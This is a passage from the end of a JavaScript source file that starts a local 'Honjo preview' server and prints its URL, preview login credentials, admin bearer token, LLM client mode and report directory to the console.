    process.exit(0);
  });

  server.listen(PORT, HOST, () => {
    console.log(`Honjo preview running at http://${HOST}:${PORT}`);
    console.log(`Login username: ${PREVIEW_USER}`);
    console.log(`Login password: ${PREVIEW_PASSWORD}`);
    console.log(`Bearer token (API/CLI): ${RAW_ADMIN_TOKEN}`);
    console.log(
      apiKey
        ? "LLM: DirectHttpLlmClient (HONJO_LLM_API_KEY set)"
        : "LLM: deterministic fallback (HONJO_LLM_API_KEY empty)",
    );
    console.log(`Report artifacts: ${reportDir}`);
  });
}

main().catch((err) => {
  console.error(err instanceof Error ? err.message : err);
  process.exit(1);
});
